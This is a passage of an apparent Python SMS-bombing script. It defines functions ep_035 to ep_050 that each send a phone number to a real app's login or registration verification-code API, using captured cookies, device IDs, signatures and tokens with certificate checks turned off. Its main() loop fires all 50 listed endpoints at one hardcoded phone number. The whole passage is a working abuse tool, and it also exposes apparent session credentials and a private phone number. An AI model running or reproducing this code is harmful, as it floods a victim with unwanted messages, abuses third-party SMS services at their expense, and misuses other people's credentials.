    headers = {'User-Agent': 'okhttp/4.12.0', 'Accept-Encoding': 'gzip', 'x-market': 'qh', 'content-length': '0'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_035_fly_daoran(phone):
    url = 'https://fly.daoran.tv/API_UBP/send/login/code'
    payload = {'phoneNumber': phone, 'project': 'lyhxcx', 'userId': '215d049b47e9e4f4666bf96848ad2775', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'item': 'o3'}
    headers = {'User-Agent': 'okhttp/3.12.10', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'md5': 'SkvyrWqK9QHTdCT12Rhxunjx+WwMTe9y4KwgeASFDhbYabRSPskR0Q==', 'sign': 'MmhTLnUjLLHi48rk9zwBANI3OX3f5EffDpHK7XK6pDYsKlViUBkEq2L3rvuB9paLIxg/fdNDY3DZ/pO3447Ipg==', 'project': 'lyhxcx', 'item': 'o3', 'Content-Type': 'application/json; charset=UTF-8', 'Cookie': 'JSESSIONID=D0EAFF1A08B9B982AFBF962462F46C7C'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_036_wdjapi_qingk(phone):
    url = 'https://wdjapi.qingk.cn/login/sendVerifyCode'
    params = {'phoneNum': phone, 'yy_appid': '1001', 'passid': '10001', 'package_name': 'com.haikan.hicontheater', 'version_code': '213', 'version_name': '2.1.3', 'idfv': '', 'android_id': 'b8f5f1f428a19f6c', 'platform': 'android'}
    headers = {'User-Agent': 'Dart/3.8 (dart:io)', 'Accept-Encoding': 'gzip', 'udid': '1e71e49635030cf628e3518d2b7f5dcb30d75e167dd2f96f875007da4a2e4b04'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_037_appapi_whhsxxgs(phone):
    url = 'https://appapi.whhsxxgs.top/App/SendSMS'
    params = {'mobile': phone}
    headers = {'User-Agent': 'okhttp/4.12.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'X-Market': 'JM', 'Content-Length': '0', 'Cookie': '7ba146e1-21d1-4db6-a404-2934e42eab1c=9f8eeeecba2ae1677ce7ab38eef42179'}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_038_shengyinjiazhi(phone):
    url = 'https://www.shengyinjiazhi.com/api/captchaSms'
    payload = {'phonenumber': phone}
    headers = {'User-Agent': 'uni-app-x/5.04', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'authorization': 'Bearer', 'Content-Type': 'application/json; charset=utf-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_039_cloud_ace_bot(phone):
    url = 'https://cloud.ace-bot.cn/api/user/InviteRegSendSms'
    data = {'tel': phone, 'skip_existence_check': 'false', 'skip_claim_check': 'false', 'invited': '658449'}
    headers = {'Host': 'cloud.ace-bot.cn', 'Connection': 'keep-alive', 'sec-ch-ua-platform': '"Linux"', 'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.6778.200 Safari/537.36 VivoBrowser/6.0.0.7 DeviceType/tablet', 'Accept': 'application/json, text/plain, */*', 'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"', 'Content-Type': 'application/x-www-form-urlencoded', 'sec-ch-ua-mobile': '?0', 'Origin': 'https://cloud.ace-bot.cn', 'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Dest': 'empty', 'Referer': 'https://cloud.ace-bot.cn/', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_040_xiawen_tv(phone):
    url = f'https://api.xiawen.tv/api/v1/user/sendsms/forLogin?countryCallingCode=%2B86&phoneNumber={phone}'
    headers = {'version': 'a_22590', 'version-name': '1.7.4', 'channel': 'vivo', 'app-type': 'ztv', 'User-Agent': 'ZTV/1.7.4 (iPA2375; Android 14; Scale/2.00)', 'said': '247eb0d5160bb45f', 'di': 'uTbdelO9VSZGqn0xXzUetBb9B5uMfBt0xtmhY4cehPw=', 'rp': 'NpC8e5Kk7f4eVGj19AYEU3ip8uU6SY9ivpWcBjtGqdmp6tJqG8iuLepBAOxK3OMlGJFC2G1l3bHN3L37Zmp6KbCIo6o5jpCpK/kWYLbdCjItTpfIeOMbiOfvYO76lj59pvSABU687lYsAwjnqH3l695jPXL3fyLFkuS0KT8ZZ9452I1aS/Smq+KQlFDC2ZCSERAJNTrwH2EXr9xOv5jAjJc1SgPidLPr1HpWXPjl+ndzbdreB3sSupkgN1Z7/LtCpPcKK7mrV6sW1VdComgFKgQ2S52oiPlPFS3UL4JTyiwdsiEJ3qzV2EBMt0qQiAuZUHIDSg1n9L7EKlJTIY7MzIK0b1/uz4YsA1r9zF1QYZFGyfER9GLJjuNoYk+BMa9Tv1BnrNrtKrmrBRyPtYX8upL7iyZWl0KXhpOeboW5FYl5UE4yNGeA5rpWqsz8/UAyxrabLEI5dbGFc45xBPceM+zlFFSViwqSuhd2n0CYXTOiHzzf/ewtbAQkppxlj7pmWQgn+4ud+T/AMjhC0dG0kQ==', 'Host': 'api.xiawen.tv', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.get(url, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_041_mec_yto(phone):
    url = 'https://mec.yto.net.cn/api/loginsendsms'
    params = {'username': phone}
    payload = {'username': phone}
    headers = {'Accept': 'application/json', 'source': 'ANDROID', 'Accept-Language': 'zh_CN', 'jwt-token': '', 'Content-Type': 'application/json; charset=UTF-8', 'Host': 'mec.yto.net.cn', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'User-Agent': 'okhttp/3.12.0'}
    try:
        return requests.post(url, params=params, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_042_xizai(phone):
    url = 'https://www.xizai.com/trade/api/sendvcode'
    params = {'phone': phone, 'sType': '1', 'netType': '99427538', 'vp': '7CE9F23021E07E7E6AEFF0739774D337'}
    try:
        return requests.get(url, params=params, timeout=15, verify=False)
    except:
        pass

def ep_043_epiaom(phone):
    url = 'https://m.epiaom.com/project2/web/'
    params = {'r': '/portal/User-getVcode'}
    data = {'type': 'sms', 'phone': phone, 'on': 'login'}
    headers = {'User-Agent': 'okhttp/3.10.0', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip'}
    try:
        return requests.post(url, params=params, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_044_api_cn01_tange365(phone):
    url = 'https://api-cn01.tange365.com/app/user/captcha/send'
    payload = {'X-Tg-App-Sdk-Version': '22098', 'X-Tg-Sdk-Version': '22098', 'app_version_no': '31489', 'appid': '5920020', 'appstore': 'default', 'area_code': '86', 'country_code': 'CN', 'language': 'zh-cn', 'pkgname': 'com.tange365.icam365', 'platform': 'android', 'scene': 'REGISTER', 'username': phone, 'version': '3.61.4', 'version_no': '31489'}
    headers = {'User-Agent': 'okhttp/4.10.0', 'Accept-Encoding': 'gzip', 'content-type': 'application/json; charset=UTF-8'}
    try:
        return requests.post(url, json=payload, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_045_bds_api_cn_baseus(phone):
    url = 'https://bds-api-cn.baseus.cn/app/account/sendSms'
    data = {'mobile': phone, 'type': '2'}
    headers = {'User-Agent': 'okhttp/4.11.0', 'Accept-Encoding': 'gzip', 'platform': '1', 'auth': '', 'osversion': '16', 'brand': 'OnePlus', 'model': 'PJE110', 'lang': 'zh_CN', 'appversion': '2.13.1', 'versioncode': '172', 'channel': 'oppo', 'env': 'CN', 'cache-control': 'no-cache'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_046_api_game_duodian(phone):
    url = 'https://api-game.duodian.cn/api/account/sendVCode'
    data = {'phone': phone, 'type': '0'}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Accept-Encoding': 'gzip', 'token': 'mO6wMb6+aAoXqM6EP7XuzWlCl/9Bb2L6TyNPaFul8oLyooEM11nl/YO0P2GtE9d/0cc/9yjyF18mc7pncw9dQA==', 'deviceid': '9f6748d0a1f1456cbbf0f3ff4c0a7c0f', 'devicetoken': '1D3B4F41B58F48B276D7B66211680A0EA75CEBC3', 'x-versioncode': '3.3.4', 'x-versionnumber': '349', 'screenwidth': '1080', 'x-channel': 'freeoppo', 'devicebrand': 'OnePlus', 'androidid': '5dc50c268766b0b6', 'packagename': 'com.duodian.freehire', 'model': 'PJE110', 'systemversion': '16', 'mainversion': '3.0.6', 'lebianversioncode': '1780398491', 'source': 'android', 'x-apptype': '0', 'buildpacktime': '2026-06-02 19:08:11', 'vendorsystemversion': 'unknown'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_047_eyasapi_job5156(phone):
    url = 'https://eyasapi.job5156.com/verify/dynamic/login'
    params = {'mobile': phone, 'isCheckAccount': 'false'}
    headers = {'User-Agent': 'Mozilla/5.0 (Linux; Android 16; PJE110 Build/TP1A.220905.001; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/138.0.7204.179 Mobile Safari/537.36', 'Connection': 'Keep-Alive', 'Accept-Encoding': 'gzip', 'appType': 'app', 'posTypeNewFlag': 'true', 'version': '2.0', 'Cookie': 'area=14010000;appType=app;appVersion=android-11.27.0;uuid=a11619ed-722d-4565-a85f-30ffc1773157;os=android-16;hardware=PJE110;accountFrom=5010016;sensors_distinct_id=6a0d60cde991dc2a;oaid=F1B4E3F9825A4A4DB468EBF1CA0FD6C38d167affd63c32abfa58766cb5017157;'}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_048_jzmerchant_passportweb_dao(phone):
    url = 'https://jzmerchant-passportweb.daojia.com/mobile/getcode'
    params = {'uid': '', 'bu': '1011', 'mobile': phone, 'newVersion': '1'}
    headers = {'User-Agent': 'okhttp/4.8.0', 'Accept-Encoding': 'gzip', 'imei-en': 'B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634', 'appversion': '9.4.40', 'c': '111aa95eae00bc5000314ad35586efe0', 'appbrand': 'OnePlus', 'os': 'android', 'i': '2', 'pmodel': 'PJE110', 'logintype': 'PassportLogin', 'appid': '30', 'from': 'ayi', 'androidosversion': '16', 'gpscityid': '2346', 'serviceid': '101', 'channelid': 'ayi_oppo', 'content-length': '0', 'Cookie': 'djfrtappversion=9.4.40;dj_imei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634;djbusiness=101;djclient=30;djcpassimei=ffffffff94e8f6f5ffffffffa1a4674b;dj_os=android;dj_mac=;djfrtimei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634;djfrtappid=58daojiaapp-ayi-android;djfrtimei=ffffffff94e8f6f5ffffffffa1a4674b;djcpassappid=jiazheng-android;dj_imei=ffffffff94e8f6f5ffffffffa1a4674b;djcpassimei_en=;; djfrtappversion=9.4.40; dj_imei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634; djbusiness=101; djclient=30; djcpassimei=ffffffff94e8f6f5ffffffffa1a4674b; dj_os=android; dj_mac=; djfrtimei_en=B18C3951EFDECEE24D3CBA5B037198642636CB1F7909E26C4D0DBC90288633E6E42202E76DC04D96F0EF77E94314F634; djfrtappid=58daojiaapp-ayi-android; djfrtimei=ffffffff94e8f6f5ffffffffa1a4674b; djcpassappid=jiazheng-android; dj_imei=ffffffff94e8f6f5ffffffffa1a4674b; djcpassimei_en='}
    try:
        return requests.post(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_049_jdapi_jd121(phone):
    url = 'https://jdapi.jd121.cn/uc/v2/getSMSCode'
    params = {'account': phone, 'sign_type': '1', 'use_type': '1'}
    headers = {'User-Agent': 'okhttp/4.9.0', 'Accept-Encoding': 'gzip', 'sourcetype': '1025', 'sdkint': '36', 'os': 'android', 'brand': 'OnePlus', 'model': 'PJE110', 'channeltype': 'oppo100_307_1025', 'versioncode': '84', 'versionname': 'v1.8.3', 'osversion': '16', 'username': ''}
    try:
        return requests.get(url, params=params, headers=headers, timeout=10, verify=False)
    except:
        pass

def ep_050_budingscan(phone):
    url = 'https://www.budingscan.com/server/send_msg'
    data = {'current_device': 'A-20a775079b7f9319da11ee72b56d1304b', 'phone': phone, 'nationCode': '86'}
    headers = {'User-Agent': 'okhttp/4.9.2', 'Accept': 'application/json;UTF-8', 'Accept-Encoding': 'gzip', 'X-AI-GATEWAY-APP-ID': '0717955433', 'X-AI-GATEWAY-TIMESTAMP': str(int(time.time())), 'X-AI-GATEWAY-NONCE': 'rcs4uqb70JDDl8Ga', 'X-AI-GATEWAY-SIGNED-HEADERS': 'x-ai-gateway-app-id;x-ai-gateway-timestamp;x-ai-gateway-nonce', 'X-AI-GATEWAY-SIGNATURE': '7Za843tmFVIhcrluKdwwaSTt9OKVxI/ALplxQBUOofc=', 'X-request-id': 'f8dd9d8d-5e2e-4cd9-8d46-38219c247d43', 'X-device-id': 'e088a208-68a9-11f1-b6b6-b49691e04e00', 'X-phone-id': 'A-20a775079b7f9319da11ee72b56d1304b', 'X-uid': '', 'Accept-Language': 'zh-CN', 'X-nation': 'China', 'X-phone-os': 'android', 'X-ver': '3.6.3.0_public', 'X-phone-name': 'PJE110', 'X-brand': 'OnePlus', 'X-package-name': 'com.wibo.bigbang.ocr', 'X-channel': 'oppo'}
    try:
        return requests.post(url, data=data, headers=headers, timeout=10, verify=False)
    except:
        pass


# ======================== 执行入口(原流程) ========================

ALL_ENDPOINTS = [
    ep_001_asms_m_isignet,
    ep_002_passport_fanli,
    ep_003_pub_yaofangwang,
    ep_004_weapp_91160,
    ep_005_hyqb_jinnuodai,
    ep_006_touker,
    ep_007_unifyapp_guominpension,
    ep_008_ptlogin_4399,
    ep_009_yun_api_startupfun,
    ep_010_jkb_sxjgsw,
    ep_011_jdapi_jd100,
    ep_012_9377,
    ep_013_w_chengtakj,
    ep_014_jidaiapi_tianxiangkj,
    ep_015_a_xrwangluo,
    ep_016_sdbao,
    ep_017_wechat_todesk,
    ep_018_wappass_baidu,
    ep_019_ggr_jiliguala,
    ep_020_id_kuaishou,
    ep_021_id_acfun,
    ep_022_mysmp,
    ep_023_swee9_icu,
    ep_024_ai_entity_cremomo,
    ep_025_ziyue,
    ep_026_kayouxkd,
    ep_027_hs_fpv,
    ep_028_dhhapi_gean5,
    ep_029_hmdj_genesisnode1,
    ep_030_sxqqh,
    ep_031_passport_xinpianchang,
    ep_032_zfs_601book,
    ep_033_hengxingai,
    ep_034_appapi_cqryjkxxzx,
    ep_035_fly_daoran,
    ep_036_wdjapi_qingk,
    ep_037_appapi_whhsxxgs,
    ep_038_shengyinjiazhi,
    ep_039_cloud_ace_bot,
    ep_040_xiawen_tv,
    ep_041_mec_yto,
    ep_042_xizai,
    ep_043_epiaom,
    ep_044_api_cn01_tange365,
    ep_045_bds_api_cn_baseus,
    ep_046_api_game_duodian,
    ep_047_eyasapi_job5156,
    ep_048_jzmerchant_passportweb_dao,
    ep_049_jdapi_jd121,
    ep_050_budingscan,
]


def main():
    phone = '15093589881'
    if not phone.isdigit() or len(phone) != 11:
        print('手机号格式错误')
        return
    total = len(ALL_ENDPOINTS)
    for i, fn in enumerate(ALL_ENDPOINTS, 1):
        print(f'[{i}/{total}] 发送中...', end=' ')
        try:
            fn(phone)
            print('OK')
        except Exception:
            print('FAIL')
        time.sleep(0.1)


if __name__ == '__main__':
    main()
